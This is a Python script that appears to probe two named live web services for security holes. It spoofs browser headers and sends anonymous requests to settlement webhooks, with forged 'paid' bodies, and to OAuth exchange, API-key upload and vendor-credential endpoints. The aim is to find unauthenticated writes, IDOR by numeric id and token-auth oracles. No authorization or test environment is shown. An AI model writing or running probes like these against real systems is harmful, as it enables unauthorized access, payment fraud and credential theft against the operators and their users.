#!/usr/bin/env python3
# k590 round2: anon endpoint probes (webhook, google exchange, upload-key, misc)
import json, time, urllib.request, urllib.error

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def raw(method, url, body=None, headers=None, timeout=20):
    base = "https://" + url.split("/")[2]
    h = {"User-Agent": UA, "Accept": "application/json, text/plain, */*", "Origin": base, "Referer": base + "/"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
        h["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), time.time() - t0
    except urllib.error.HTTPError as e:
        try: b = e.read().decode("utf-8", "replace")
        except Exception: b = ""
        return e.code, b, time.time() - t0
    except Exception as ex:
        return -1, repr(ex), time.time() - t0

def show(tag, m, u, st, bb, dt):
    print(f"[{tag}] {m} {u} -> {st} ({dt:.1f}s) {bb[:350].replace(chr(10),' ')}", flush=True)

G = "https://g.hotkey.top"
K = "https://1keys.ai"

def main():
    print("K590R2 START", time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()), flush=True)

    # 1. BGG settlement webhook — unauthenticated write? IDOR by id?
    bodies = [{}, {"id": 1}, {"settlement_id": 1}, {"account_id": 1, "status": "paid"},
              {"event": "settlement", "data": {"id": 1}}, "notjson"]
    for i, b in enumerate(bodies):
        st, bb, dt = raw("POST", G + "/api/webhooks/bgg/settlement", b)
        show(f"WH{i}", "POST", "/api/webhooks/bgg/settlement " + (json.dumps(b)[:60]), st, bb, dt); time.sleep(0.6)
    st, bb, dt = raw("GET", G + "/api/webhooks/bgg/settlement"); show("WHg", "GET", "/api/webhooks/bgg/settlement", st, bb, dt); time.sleep(0.5)

    # 2. Google OAuth login exchange anon
    for i, b in enumerate([{}, {"code": "abc"}, {"code": "abc", "state": "x"}, {"id_token": "x"}]):
        st, bb, dt = raw("POST", G + "/api/auth/google/exchange", b)
        show(f"GE{i}", "POST", "/api/auth/google/exchange " + json.dumps(b)[:60], st, bb, dt); time.sleep(0.6)
    st, bb, dt = raw("GET", G + "/api/auth/google/url"); show("GEu", "GET", "/api/auth/google/url", st, bb, dt); time.sleep(0.5)
    st, bb, dt = raw("GET", G + "/api/auth/google/config"); show("GEc", "GET", "/api/auth/google/config", st, bb, dt); time.sleep(0.5)

    # 3. upload-key / upload-settings / gemini-test anon
    for i, (m, p, b) in enumerate([("POST", "/api/upload-key", {}), ("POST", "/api/upload-key", {"key": "x"}),
                                   ("GET", "/api/upload-key", None), ("POST", "/api/gemini-test", {"key": "x"}),
                                   ("GET", "/api/gemini-test", None), ("GET", "/api/upload-settings", None),
                                   ("POST", "/api/upload-settings", {}), ("GET", "/api/pending-uploads", None),
                                   ("POST", "/api/pending-uploads", {}), ("GET", "/api/announcements", None)]):
        st, bb, dt = raw(m, G + p, b)
        show(f"UK{i}", m, p, st, bb, dt); time.sleep(0.5)

    # 4. 1keys.ai anon endpoints of interest (direct oracle-ish / id routes)
    for i, (m, p, b) in enumerate([
        ("POST", "/api/user/oauth/onboard", {}), ("POST", "/api/user/oauth/onboard", {"code": "x", "state": "y", "mode": "vt"}),
        ("GET", "/api/user/vendors/credentials/1", None), ("PUT", "/api/user/vendors/credentials/1/notes", {"notes": "x"}),
        ("POST", "/api/user/accounts/1/check-billing?mode=vt", {}), ("GET", "/api/user/oauth/url?mode=vt", None),
        ("POST", "/api/auth/direct", {"token": "abcdef"}), ("POST", "/api/auth/direct", {"token": "abcdefghijklmnop"}),
        ("GET", "/api/auth/me", None), ("GET", "/api/supplier/subusers/1", None)]):
        st, bb, dt = raw(m, K + p, b)
        show(f"K{i}", m, p, st, bb, dt); time.sleep(0.5)

    print("K590R2 DONE", time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()), flush=True)

if __name__ == "__main__":
    main()
